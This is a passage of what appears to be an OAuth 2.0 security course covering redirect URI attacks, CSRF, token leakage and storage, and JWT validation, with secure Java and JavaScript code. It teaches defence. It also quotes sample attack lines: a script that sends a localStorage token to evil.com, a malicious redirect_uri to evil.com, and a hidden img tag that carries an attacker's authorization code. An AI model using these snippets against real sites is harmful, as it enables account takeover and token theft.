              │ NO               │                  │ YES
              ▼                  │                  ▼
    ┌─────────────────┐         │        ┌─────────────────────┐
    │ Client          │         │        │ Can app open a      │
    │ Credentials     │         │        │ browser?            │
    └─────────────────┘         │        └──────────┬──────────┘
                                │                   │
                                │        ┌──────────┼──────────┐
                                │        │ NO       │          │ YES
                                │        ▼          │          ▼
                                │  ┌───────────┐   │   ┌─────────────────┐
                                │  │ Device    │   │   │ Can app keep    │
                                │  │ Code      │   │   │ a secret?       │
                                │  └───────────┘   │   └────────┬────────┘
                                │                  │            │
                                │                  │   ┌────────┼────────┐
                                │                  │   │ NO     │        │ YES
                                │                  │   ▼        │        ▼
                                │            ┌───────────┐    ┌───────────────┐
                                │            │ Auth Code │    │ Auth Code     │
                                │            │ + PKCE    │    │ (standard)    │
                                │            └───────────┘    └───────────────┘
```

---

## ✅ SECURITY CHECKLIST FOR SESSION 11
```
□ Use Authorization Code (not Implicit) for web apps
□ Use PKCE for ALL public clients (SPA, mobile, desktop)
□ Always use state parameter (CSRF protection)
□ Validate redirect_uri exactly (no wildcards)
□ Store client_secret securely (env vars, secrets manager)
□ Use short-lived access tokens (1 hour max)
□ Implement refresh token rotation
□ Validate tokens on resource server
□ Use HTTPS everywhere
□ Log all token requests for auditing
□ Implement token revocation
□ Never expose tokens in URLs or logs
```

---

## 🚫 COMMON MISTAKES
```
1. "We use Implicit Grant for our SPA"
   → DEPRECATED! Use Authorization Code + PKCE instead.
   → Token in URL fragment is insecure.

2. "We store client_secret in our mobile app"
   → Public clients CANNOT keep secrets!
   → Use PKCE, don't use client_secret.

3. "We skip the state parameter for simplicity"
   → Opens CSRF attacks. Always use state.
   → Validate it matches on callback.

4. "We allow redirect_uri=https://app.com/*"
   → Wildcards allow redirect attacks!
   → Match exact URI only.

5. "Our access tokens last 30 days"
   → Too long! If stolen, attacker has month of access.
   → Use short access tokens + refresh tokens.

6. "We use OAuth for authentication"
   → OAuth is authorization, not authentication.
   → Use OpenID Connect for identity (Session 13).
```

---

# SESSION 12: OAUTH 2.0 PART 2 - SECURITY DEEP DIVE Vulnerabilities, Attacks, and Secure Implementation

## 1. OAUTH ATTACK SURFACE OVERVIEW

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH ATTACK SURFACE                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Every step in OAuth flow is a potential attack vector:                 │
│                                                                         │
│   ┌─────────────────────────────────────────────────────────────────┐   │
│   │                                                                 │   │
│   │  ① Authorization Request                                        │   │
│   │     • Redirect URI manipulation                                 │   │
│   │     • Scope manipulation                                        │   │
│   │     • CSRF (missing/weak state)                                 │   │
│   │     • Client impersonation                                      │   │
│   │                                                                 │   │
│   │  ② User Authentication                                          │   │
│   │     • Phishing via look-alike consent screen                    │   │
│   │     • Clickjacking on consent page                              │   │
│   │                                                                 │   │
│   │  ③ Authorization Response                                       │   │
│   │     • Code interception (PKCE prevents this)                    │   │
│   │     • Token leakage in referrer header                          │   │
│   │     • Token in browser history (Implicit flow)                  │   │
│   │                                                                 │   │
│   │  ④ Token Exchange                                               │   │
│   │     • Code replay                                               │   │
│   │     • Client secret theft                                       │   │
│   │     • Token substitution                                        │   │
│   │                                                                 │   │
│   │  ⑤ Resource Access                                              │   │
│   │     • Token theft from storage                                  │   │
│   │     • Insufficient token validation                             │   │
│   │     • Token scope bypass                                        │   │
│   │                                                                 │   │
│   │  ⑥ Token Refresh                                                │   │
│   │     • Refresh token theft                                       │   │
│   │     • Missing rotation                                          │   │
│   │                                                                 │   │
│   └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 2. REDIRECT URI ATTACKS

### The Attack

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      REDIRECT URI MANIPULATION                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ATTACK SCENARIO:                                                       │
│                                                                         │
│  Legitimate flow:                                                       │
│  /authorize?                                                            │
│    client_id=legit-app&                                                 │
│    redirect_uri=https://legit-app.com/callback    ← Correct             │
│                                                                         │
│  Attacker modifies redirect:                                            │
│  /authorize?                                                            │
│    client_id=legit-app&                                                 │
│    redirect_uri=https://evil.com/steal    ← ATTACKER'S SITE!            │
│                                                                         │
│                                                                         │
│  ATTACK FLOW:                                                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Attacker crafts malicious URL with evil redirect_uri        │    │
│  │                                                                 │    │
│  │  2. Attacker sends link to victim:                              │    │
│  │     "Check out this cool app: https://auth.google.com/          │    │
│  │      authorize?client_id=legit&redirect_uri=https://evil.com"   │    │
│  │                                                                 │    │
│  │  3. Victim clicks, sees legitimate Google login                 │    │
│  │                                                                 │    │
│  │  4. Victim logs in, approves access                             │    │
│  │                                                                 │    │
│  │  5. Google redirects to: https://evil.com/steal?code=AUTH_CODE  │    │
│  │                                                                 │    │
│  │  6. Attacker's site captures the authorization code!            │    │
│  │                                                                 │    │
│  │  7. Attacker exchanges code for token → Has victim's access!    │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Redirect URI Variations

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      REDIRECT URI ATTACK VARIATIONS                     │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  1. COMPLETELY DIFFERENT DOMAIN                                         │
│     Registered: https://app.com/callback                                │
│     Attack:     https://evil.com/callback                               │
│     Prevention: Exact match validation                                  │
│                                                                         │
│  2. SUBDOMAIN MANIPULATION                                              │
│     Registered: https://app.com/callback                                │
│     Attack:     https://evil.app.com/callback                           │
│     Prevention: Don't allow subdomain wildcards                         │
│                                                                         │
│  3. PATH MANIPULATION                                                   │
│     Registered: https://app.com/callback                                │
│     Attack:     https://app.com/callback/../../../evil                  │
│     Prevention: Normalize paths before comparison                       │
│                                                                         │
│  4. OPEN REDIRECT CHAINING                                              │
│     Registered: https://app.com/callback                                │
│     Attack:     https://app.com/callback?next=https://evil.com          │
│     If callback has open redirect, token leaks!                         │
│     Prevention: No open redirects on callback page                      │
│                                                                         │
│  5. FRAGMENT MANIPULATION (Implicit flow)                               │
│     Registered: https://app.com/callback                                │
│     Attack:     https://app.com/callback#access_token=xxx               │
│     Token in fragment sent to attacker-controlled page                  │
│     Prevention: Use Authorization Code + PKCE, not Implicit             │
│                                                                         │
│  6. PORT MANIPULATION                                                   │
│     Registered: https://app.com/callback                                │
│     Attack:     https://app.com:8080/callback                           │
│     Prevention: Include port in validation                              │
│                                                                         │
│  7. SCHEME MANIPULATION                                                 │
│     Registered: https://app.com/callback                                │
│     Attack:     http://app.com/callback                                 │
│     Token sent over HTTP (interceptable)                                │
│     Prevention: Always require HTTPS                                    │
│                                                                         │
│  8. UNICODE/HOMOGRAPH                                                   │
│     Registered: https://app.com/callback                                │
│     Attack:     https://аpp.com/callback (Cyrillic 'а')                 │
│     Prevention: Normalize Unicode before comparison                     │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Secure Redirect URI Validation

```java
@Service
public class RedirectUriValidator {
    
    /**
     * Validates redirect_uri against registered URIs.
     * MUST be exact match - no wildcards, no partial matches!
     */
    public boolean validateRedirectUri(String clientId, String redirectUri) {
        // Get registered URIs for client
        Set<String> registeredUris = clientRepository.getRedirectUris(clientId);
        
        if (registeredUris == null || registeredUris.isEmpty()) {
            log.warn("No redirect URIs registered for client: {}", clientId);
            return false;
        }
        
        // Normalize the incoming URI
        String normalizedUri = normalizeUri(redirectUri);
        
        if (normalizedUri == null) {
            log.warn("Invalid redirect_uri format: {}", redirectUri);
            return false;
        }
        
        // EXACT MATCH only
        for (String registered : registeredUris) {
            String normalizedRegistered = normalizeUri(registered);
            if (normalizedUri.equals(normalizedRegistered)) {
                return true;
            }
        }
        
        log.warn("redirect_uri not in registered list. Got: {}, Registered: {}", 
                 redirectUri, registeredUris);
        return false;
    }
    
    private String normalizeUri(String uri) {
        try {
            URI parsed = new URI(uri);
            
            // Reject non-HTTPS (except localhost for development)
            if (!"https".equals(parsed.getScheme())) {
                if (!("http".equals(parsed.getScheme()) && 
                      isLocalhost(parsed.getHost()))) {
                    log.warn("Non-HTTPS redirect_uri rejected: {}", uri);
                    return null;
                }
            }
            
            // Reject URIs with fragments
            if (parsed.getFragment() != null) {
                log.warn("redirect_uri with fragment rejected: {}", uri);
                return null;
            }
            
            // Normalize: lowercase scheme and host, remove default ports
            String scheme = parsed.getScheme().toLowerCase();
            String host = parsed.getHost().toLowerCase();
            int port = parsed.getPort();
            String path = parsed.getPath();
            String query = parsed.getQuery();
            
            // Remove default ports
            if ((scheme.equals("https") && port == 443) ||
                (scheme.equals("http") && port == 80)) {
                port = -1;
            }
            
            // Normalize path (remove trailing slash, normalize ..)
            if (path == null || path.isEmpty()) {
                path = "/";
            }
            path = Paths.get(path).normalize().toString();
            
            // Reconstruct
            StringBuilder normalized = new StringBuilder();
            normalized.append(scheme).append("://").append(host);
            if (port != -1) {
                normalized.append(":").append(port);
            }
            normalized.append(path);
            if (query != null) {
                normalized.append("?").append(query);
            }
            
            return normalized.toString();
            
        } catch (URISyntaxException e) {
            log.warn("Malformed redirect_uri: {}", uri);
            return null;
        }
    }
    
    private boolean isLocalhost(String host) {
        return "localhost".equals(host) || 
               "127.0.0.1".equals(host) ||
               "::1".equals(host);
    }
}
```

---

## 3. CSRF ATTACKS AND STATE PARAMETER

### The Attack
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      OAUTH CSRF ATTACK                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ATTACK SCENARIO: Attacker links their account to victim's session      │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. Attacker starts OAuth flow with their Google account        │    │
│  │                                                                 │    │
│  │  2. Attacker gets redirect with authorization code:             │    │
│  │     https://app.com/callback?code=ATTACKER_CODE                 │    │
│  │                                                                 │    │
│  │  3. Attacker STOPS - doesn't complete the flow                  │    │
│  │                                                                 │    │
│  │  4. Attacker tricks victim into visiting that URL:              │    │
│  │     - Email: "Complete your registration here"                  │    │
│  │     - Hidden img tag: <img src="https://app.com/callback?       │    │
│  │                             code=ATTACKER_CODE">                │    │
│  │                                                                 │    │
│  │  5. Victim's browser visits the callback URL                    │    │
│  │                                                                 │    │
│  │  6. App exchanges ATTACKER's code for ATTACKER's tokens         │    │
│  │                                                                 │    │
│  │  7. App links ATTACKER's Google account to VICTIM's session!    │    │
│  │                                                                 │    │
│  │  RESULT: Attacker can now login to victim's account             │    │
│  │          using "Login with Google" with attacker's Google!      │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WHY THIS WORKS:                                                        │
│  • Authorization code is valid (it's attacker's)                        │
│  • App doesn't verify WHO initiated the flow                            │
│  • App blindly links the account to current session                     │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### State Parameter Protection
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      STATE PARAMETER                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  STATE = Random value that ties authorization request to callback       │
│                                                                         │
│  SECURE FLOW:                                                           │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  1. User clicks "Login with Google"                             │    │
│  │                                                                 │    │
│  │  2. App generates random state:                                 │    │
│  │     state = SecureRandom.hex(32)  // "a1b2c3d4e5..."            │    │
│  │                                                                 │    │
│  │  3. App stores state in session:                                │    │
│  │     session.setAttribute("oauth_state", state)                  │    │
│  │                                                                 │    │
│  │  4. App redirects to auth server:                               │    │
│  │     /authorize?client_id=xxx&state=a1b2c3d4e5...                │    │
│  │                                                                 │    │
│  │  5. User logs in, approves                                      │    │
│  │                                                                 │    │
│  │  6. Auth server redirects back:                                 │    │
│  │     /callback?code=AUTH_CODE&state=a1b2c3d4e5...                │    │
│  │                                                                 │    │
│  │  7. App validates state:                                        │    │
│  │     if (callback_state != session.oauth_state) {                │    │
│  │         throw SecurityException("CSRF detected!");              │    │
│  │     }                                                           │    │
│  │                                                                 │    │
│  │  8. Only proceed if state matches                               │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│                                                                         │
│  WHY THIS PREVENTS CSRF:                                                │
│  • Attacker doesn't know victim's state value                           │
│  • Attacker's URL has attacker's state (or no state)                    │
│  • Victim's session has different state value                           │
│  • Mismatch → request rejected!                                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Secure State Implementation


```java
@Service
public class OAuthStateService {
    
    private static final SecureRandom secureRandom = new SecureRandom();
    private static final int STATE_LENGTH = 32; // bytes
    private static final int STATE_EXPIRY_MINUTES = 10;
    
    /**
     * Generate cryptographically secure state parameter
     */
    public String generateState(HttpSession session) {
        byte[] bytes = new byte[STATE_LENGTH];
        secureRandom.nextBytes(bytes);
        String state = Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
        
        // Store with timestamp for expiry checking
        OAuthState oauthState = new OAuthState(state, Instant.now());
        session.setAttribute("oauth_state", oauthState);
        
        return state;
    }
    
    /**
     * Validate state from callback
     */
    public void validateState(String receivedState, HttpSession session) {
        OAuthState storedState = (OAuthState) session.getAttribute("oauth_state");
        
        // Remove state immediately (one-time use)
        session.removeAttribute("oauth_state");
        
        // Check if state exists
        if (storedState == null) {
            throw new OAuth2AuthenticationException(
                "No state found in session. Possible CSRF attack.");
        }
        
        // Check expiry
        if (storedState.getCreatedAt()
                .plus(STATE_EXPIRY_MINUTES, ChronoUnit.MINUTES)
                .isBefore(Instant.now())) {
            throw new OAuth2AuthenticationException(
                "State expired. Please try again.");
        }
        
        // Constant-time comparison to prevent timing attacks
        if (!MessageDigest.isEqual(
                storedState.getValue().getBytes(StandardCharsets.UTF_8),
                receivedState.getBytes(StandardCharsets.UTF_8))) {
            throw new OAuth2AuthenticationException(
                "State mismatch. Possible CSRF attack.");
        }
    }
    
    @Data
    @AllArgsConstructor
    private static class OAuthState implements Serializable {
        private String value;
        private Instant createdAt;
    }
}

// For SPAs (no server session), use signed state
@Service
public class StatelessOAuthStateService {
    
    @Value("${oauth.state.secret}")
    private String stateSecret;
    
    /**
     * Create signed state for stateless apps (SPAs)
     */
    public String generateSignedState(String nonce) {
        long timestamp = System.currentTimeMillis();
        String data = nonce + ":" + timestamp;
        String signature = hmacSha256(data, stateSecret);
        return Base64.getUrlEncoder().encodeToString(
            (data + ":" + signature).getBytes(StandardCharsets.UTF_8));
    }
    
    /**
     * Validate signed state
     */
    public boolean validateSignedState(String state, String expectedNonce) {
        try {
            String decoded = new String(
                Base64.getUrlDecoder().decode(state), 
                StandardCharsets.UTF_8);
            String[] parts = decoded.split(":");
            
            if (parts.length != 3) return false;
            
            String nonce = parts[0];
            long timestamp = Long.parseLong(parts[1]);
            String signature = parts[2];
            
            // Verify nonce matches
            if (!nonce.equals(expectedNonce)) return false;
            
            // Verify not expired (10 minutes)
            if (System.currentTimeMillis() - timestamp > 600_000) return false;
            
            // Verify signature
            String expectedSignature = hmacSha256(nonce + ":" + timestamp, stateSecret);
            return MessageDigest.isEqual(
                signature.getBytes(StandardCharsets.UTF_8),
                expectedSignature.getBytes(StandardCharsets.UTF_8));
                
        } catch (Exception e) {
            return false;
        }
    }
    
    private String hmacSha256(String data, String key) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key.getBytes(StandardCharsets.UTF_8), "HmacSHA256"));
            return Base64.getUrlEncoder().withoutPadding()
                .encodeToString(mac.doFinal(data.getBytes(StandardCharsets.UTF_8)));
        } catch (Exception e) {
            throw new RuntimeException("HMAC calculation failed", e);
        }
    }
}
```

---

## 4. TOKEN SECURITY

### Token Leakage Vectors
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      TOKEN LEAKAGE VECTORS                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  1. REFERRER HEADER LEAKAGE                                             │
│  ────────────────────────                                               │
│  If token is in URL and user clicks external link:                      │
│  https://app.com/page?access_token=secret123                            │
│  User clicks link to: https://external.com                              │
│  External site receives: Referer: https://app.com/page?access_token=... │
│                                                                         │
│  PREVENTION:                                                            │
│  • Never put tokens in URLs                                             │
│  • Set Referrer-Policy: no-referrer                                     │
│  • Use Authorization header for API calls                               │
│                                                                         │
│                                                                         │
│  2. BROWSER HISTORY                                                     │
│  ─────────────────                                                      │
│  Implicit flow puts token in URL fragment:                              │
│  https://app.com/callback#access_token=secret123                        │
│  Fragment IS saved in browser history!                                  │
│                                                                         │
│  PREVENTION:                                                            │
│  • Don't use Implicit flow (use Auth Code + PKCE)                       │
│  • Clear URL fragment immediately after reading                         │
│                                                                         │
│                                                                         │
│  3. SERVER LOGS                                                         │
│  ────────────                                                           │
│  GET /api/data?access_token=secret123                                   │
│  Web server logs: "GET /api/data?access_token=secret123 200"            │
│                                                                         │
│  PREVENTION:                                                            │
│  • Use Authorization header, not query params                           │
│  • Configure log sanitization                                           │
│                                                                         │
│                                                                         │
│  4. XSS ATTACKS                                                         │
│  ────────────                                                           │
│  If tokens stored in localStorage/sessionStorage:                       │
│  <script>fetch('https://evil.com?token='+localStorage.token)</script>   │
│                                                                         │
│  PREVENTION:                                                            │
│  • Store access tokens in memory only                                   │
│  • Store refresh tokens in HttpOnly cookies                             │
│  • Implement strong CSP                                                 │
│                                                                         │
│                                                                         │
│  5. NETWORK INTERCEPTION                                                │
│  ───────────────────────                                                │
│  Token sent over HTTP (not HTTPS)                                       │
│                                                                         │
│  PREVENTION:                                                            │
│  • HTTPS everywhere, always                                             │
│  • HSTS header                                                          │
│                                                                         │
│                                                                         │
│  6. THIRD-PARTY SCRIPTS                                                 │
│  ────────────────────                                                   │
│  Analytics/tracking scripts can access DOM and JavaScript variables     │
│                                                                         │
│  PREVENTION:                                                            │
│  • Audit third-party scripts                                            │
│  • Use CSP to restrict script sources                                   │
│  • Store tokens in closures, not global variables                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Secure Token Storage
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      TOKEN STORAGE STRATEGIES                           │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌──────────────────┬───────────────────────────────────────────────┐  │
│  │ Storage Method   │ Security Analysis                             │  │
│  ├──────────────────┼───────────────────────────────────────────────┤  │
│  │                  │                                               │  │
│  │ localStorage     │ ❌ Vulnerable to XSS                          │  │
│  │                  │ ❌ Persists across sessions                   │  │
│  │                  │ ❌ Accessible to all scripts                  │  │
│  │                  │ VERDICT: Never use for tokens                 │  │
│  │                  │                                               │  │
│  ├──────────────────┼───────────────────────────────────────────────┤  │
│  │ sessionStorage   │ ❌ Still vulnerable to XSS                    │  │
│  │                  │ ✅ Cleared when tab closes                    │  │
│  │                  │ VERDICT: Slightly better, still avoid         │  │
│  │                  │                                               │  │
│  ├──────────────────┼───────────────────────────────────────────────┤  │
│  │ Cookie           │ ✅ HttpOnly prevents XSS access               │  │
│  │ (HttpOnly)       │ ✅ Secure flag ensures HTTPS                  │  │
│  │                  │ ⚠️ Vulnerable to CSRF (use SameSite)          │  │
│  │                  │ VERDICT: Good for refresh tokens              │  │
│  │                  │                                               │  │
│  ├──────────────────┼───────────────────────────────────────────────┤  │
│  │ JavaScript       │ ✅ Not accessible from DOM                    │  │
│  │ Memory           │ ✅ Cleared on page refresh                    │  │
│  │ (closure/var)    │ ⚠️ Lost on refresh (use refresh token)        │  │
│  │                  │ VERDICT: Best for access tokens               │  │
│  │                  │                                               │  │
│  └──────────────────┴───────────────────────────────────────────────┘  │
│                                                                         │
│                                                                         │
│  RECOMMENDED PATTERN:                                                   │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  ACCESS TOKEN:  In-memory JavaScript variable                   │    │
│  │                 • Lost on page refresh (acceptable)             │    │
│  │                 • Short-lived (5-15 minutes)                    │    │
│  │                 • Get new one using refresh token               │    │
│  │                                                                 │    │
│  │  REFRESH TOKEN: HttpOnly Secure SameSite=Strict cookie          │    │
│  │                 • Not accessible to JavaScript                  │    │
│  │                 • Sent only to your auth endpoint               │    │
│  │                 • Long-lived (days/weeks)                       │    │
│  │                 • Used only to get new access tokens            │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Secure Token Handling in SPA


```javascript
// Secure token management for SPA

class TokenManager {
  // Private variable - not accessible from console/XSS
  #accessToken = null;
  #tokenExpiry = null;
  
  // Store access token in memory only
  setAccessToken(token, expiresIn) {
    this.#accessToken = token;
    this.#tokenExpiry = Date.now() + (expiresIn * 1000) - 60000; // 1 min buffer
  }
  
  getAccessToken() {
    if (!this.#accessToken || Date.now() > this.#tokenExpiry) {
      return null; // Token expired or not set
    }
    return this.#accessToken;
  }
  
  clearTokens() {
    this.#accessToken = null;
    this.#tokenExpiry = null;
  }
  
  isAuthenticated() {
    return this.getAccessToken() !== null;
  }
}

const tokenManager = new TokenManager();

// Axios interceptor for automatic token refresh
axios.interceptors.request.use(
  async (config) => {
    let token = tokenManager.getAccessToken();
    
    // If token is expired or missing, try to refresh
    if (!token) {
      try {
        token = await refreshAccessToken();
      } catch (error) {
        // Refresh failed, redirect to login
        window.location.href = '/login';
        return Promise.reject(error);
      }
    }
    
    config.headers.Authorization = `Bearer ${token}`;
    return config;
  },
  (error) => Promise.reject(error)
);

// Refresh token function
async function refreshAccessToken() {
  // Refresh token is in HttpOnly cookie, sent automatically
  const response = await axios.post('/auth/refresh', {}, {
    withCredentials: true, // Send cookies
  });
  
  const { access_token, expires_in } = response.data;
  tokenManager.setAccessToken(access_token, expires_in);
  
  return access_token;
}

// On page load, try to get token using refresh token
async function initializeAuth() {
  try {
    await refreshAccessToken();
    console.log('Authenticated via refresh token');
  } catch (error) {
    console.log('Not authenticated');
  }
}

// Call on app startup
initializeAuth();
```

---

## 5. ACCESS TOKEN VALIDATION

### Token Validation on Resource Server
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ACCESS TOKEN VALIDATION                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Two approaches:                                                        │
│                                                                         │
│  1. TOKEN INTROSPECTION (Opaque Tokens)                                 │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Resource Server              Auth Server                       │    │
│  │       │                            │                            │    │
│  │       │  POST /introspect          │                            │    │
│  │       │  token=abc123              │                            │    │
│  │       │─────────────────────────►  │                            │    │
│  │       │                            │                            │    │
│  │       │  {                         │                            │    │
│  │       │    "active": true,         │                            │    │
│  │       │    "sub": "user123",       │                            │    │
│  │       │    "scope": "read write",  │                            │    │
│  │       │    "exp": 1640000000       │                            │    │
│  │       │  }                         │                            │    │
│  │       │◄─────────────────────────  │                            │    │
│  │       │                            │                            │    │
│  │  Pros: Immediate revocation, centralized control                │    │
│  │  Cons: Network latency on every request, auth server load       │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  2. LOCAL JWT VALIDATION (Self-Contained Tokens)                        │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Resource Server validates JWT locally:                         │    │
│  │                                                                 │    │
│  │  1. Verify signature (using auth server's public key)           │    │
│  │  2. Check exp claim (not expired)                               │    │
│  │  3. Check nbf claim (not before)                                │    │
│  │  4. Check iss claim (correct issuer)                            │    │
│  │  5. Check aud claim (intended for this resource)                │    │
│  │  6. Check scope claim (has required permissions)                │    │
│  │                                                                 │    │
│  │  Pros: No network call, very fast                               │    │
│  │  Cons: Can't revoke until expiry (use short expiry)             │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### JWT Validation Implementation


```java
@Configuration
@EnableWebSecurity
public class ResourceServerConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/public/**").permitAll()
                .requestMatchers("/api/**").authenticated()
            )
            .oauth2ResourceServer(oauth2 -> oauth2
                .jwt(jwt -> jwt
                    .decoder(jwtDecoder())
                    .jwtAuthenticationConverter(jwtAuthenticationConverter())
                )
            );
        
        return http.build();
    }
    
    @Bean
    public JwtDecoder jwtDecoder() {
        // Fetch public keys from auth server's JWKS endpoint
        NimbusJwtDecoder jwtDecoder = NimbusJwtDecoder
            .withJwkSetUri("https://auth.example.com/.well-known/jwks.json")
            .build();
        
        // Add custom validation
        OAuth2TokenValidator<Jwt> validator = new DelegatingOAuth2TokenValidator<>(
            JwtValidators.createDefaultWithIssuer("https://auth.example.com"),
            new AudienceValidator("my-resource-server"),
            new ScopeValidator()
        );
        
        jwtDecoder.setJwtValidator(validator);
        
        return jwtDecoder;
    }
    
    @Bean
    public JwtAuthenticationConverter jwtAuthenticationConverter() {
        JwtGrantedAuthoritiesConverter authoritiesConverter = 
            new JwtGrantedAuthoritiesConverter();
        authoritiesConverter.setAuthoritiesClaimName("scope");
        authoritiesConverter.setAuthorityPrefix("SCOPE_");
        
        JwtAuthenticationConverter converter = new JwtAuthenticationConverter();
        converter.setJwtGrantedAuthoritiesConverter(authoritiesConverter);
        
        return converter;
    }
}

// Custom validators
public class AudienceValidator implements OAuth2TokenValidator<Jwt> {
    
    private final String expectedAudience;
    
    public AudienceValidator(String expectedAudience) {
        this.expectedAudience = expectedAudience;
    }
    
    @Override
    public OAuth2TokenValidatorResult validate(Jwt jwt) {
        List<String> audiences = jwt.getAudience();
        
        if (audiences == null || !audiences.contains(expectedAudience)) {
            return OAuth2TokenValidatorResult.failure(
                new OAuth2Error("invalid_token", 
                    "Token not intended for this resource server", null));
        }
        
        return OAuth2TokenValidatorResult.success();
    }
}

public class ScopeValidator implements OAuth2TokenValidator<Jwt> {
    
    @Override
    public OAuth2TokenValidatorResult validate(Jwt jwt) {
        String scope = jwt.getClaimAsString("scope");
        
        if (scope == null || scope.isEmpty()) {
            return OAuth2TokenValidatorResult.failure(
                new OAuth2Error("invalid_token", "Token has no scopes", null));
        }
        
        // Additional scope validation logic...
        
        return OAuth2TokenValidatorResult.success();
    }
}

// Controller with scope-based access control
@RestController
@RequestMapping("/api")
public class ResourceController {
    
    @GetMapping("/data")
    @PreAuthorize("hasAuthority('SCOPE_read')")
    public ResponseEntity<Data> readData() {
        // Requires 'read' scope
        return ResponseEntity.ok(dataService.getData());
    }
    
    @PostMapping("/data")
    @PreAuthorize("hasAuthority('SCOPE_write')")
    public ResponseEntity<Data> writeData(@RequestBody Data data) {
        // Requires 'write' scope
        return ResponseEntity.ok(dataService.saveData(data));
    }
    
    @DeleteMapping("/data/{id}")
    @PreAuthorize("hasAuthority('SCOPE_admin')")
    public ResponseEntity<Void> deleteData(@PathVariable Long id) {
        // Requires 'admin' scope
        dataService.deleteData(id);
        return ResponseEntity.noContent().build();
    }
}
```

---

## 6. BUILDING A SECURE AUTHORIZATION SERVER

### Spring Authorization Server Setup


```java
// build.gradle
dependencies {
    implementation 'org.springframework.boot:spring-boot-starter-oauth2-authorization-server'
    implementation 'org.springframework.boot:spring-boot-starter-security'
    implementation 'org.springframework.boot:spring-boot-starter-data-jpa'
}

// Main Authorization Server Configuration
@Configuration
public class AuthorizationServerConfig {
    
    @Bean
    @Order(1)
    public SecurityFilterChain authorizationServerSecurityFilterChain(HttpSecurity http) 
            throws Exception {
        
        OAuth2AuthorizationServerConfiguration.applyDefaultSecurity(http);
        
        http.getConfigurer(OAuth2AuthorizationServerConfigurer.class)
            .oidc(Customizer.withDefaults());  // Enable OpenID Connect
        
        http
            .exceptionHandling(exceptions -> exceptions
                .defaultAuthenticationEntryPointFor(
                    new LoginUrlAuthenticationEntryPoint("/login"),
                    new MediaTypeRequestMatcher(MediaType.TEXT_HTML)
                )
            )
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(Customizer.withDefaults()));
        
        return http.build();
    }
    
    @Bean
    @Order(2)
    public SecurityFilterChain defaultSecurityFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/login", "/error").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(form -> form
                .loginPage("/login")
            );
        
        return http.build();
    }
    
    @Bean
    public RegisteredClientRepository registeredClientRepository(
            PasswordEncoder passwordEncoder) {
        
        // Web application client (confidential)
        RegisteredClient webClient = RegisteredClient.withId(UUID.randomUUID().toString())
            .clientId("web-app")
            .clientSecret(passwordEncoder.encode("web-secret"))
            .clientAuthenticationMethod(ClientAuthenticationMethod.CLIENT_SECRET_BASIC)
            .authorizationGrantType(AuthorizationGrantType.AUTHORIZATION_CODE)
            .authorizationGrantType(AuthorizationGrantType.REFRESH_TOKEN)
            .redirectUri("https://app.example.com/callback")
            .redirectUri("https://app.example.com/silent-refresh")
            .scope(OidcScopes.OPENID)
            .scope(OidcScopes.PROFILE)
            .scope(OidcScopes.EMAIL)
            .scope("api:read")
            .scope("api:write")
            .tokenSettings(TokenSettings.builder()
                .accessTokenTimeToLive(Duration.ofMinutes(15))
                .refreshTokenTimeToLive(Duration.ofDays(7))
                .reuseRefreshTokens(false)  // Rotation enabled
                .build())
            .clientSettings(ClientSettings.builder()
                .requireAuthorizationConsent(true)
                .requireProofKey(false)  // PKCE optional for confidential clients
                .build())
            .build();
        
        // SPA client (public - PKCE required)
        RegisteredClient spaClient = RegisteredClient.withId(UUID.randomUUID().toString())
            .clientId("spa-app")
            // No client secret for public clients!
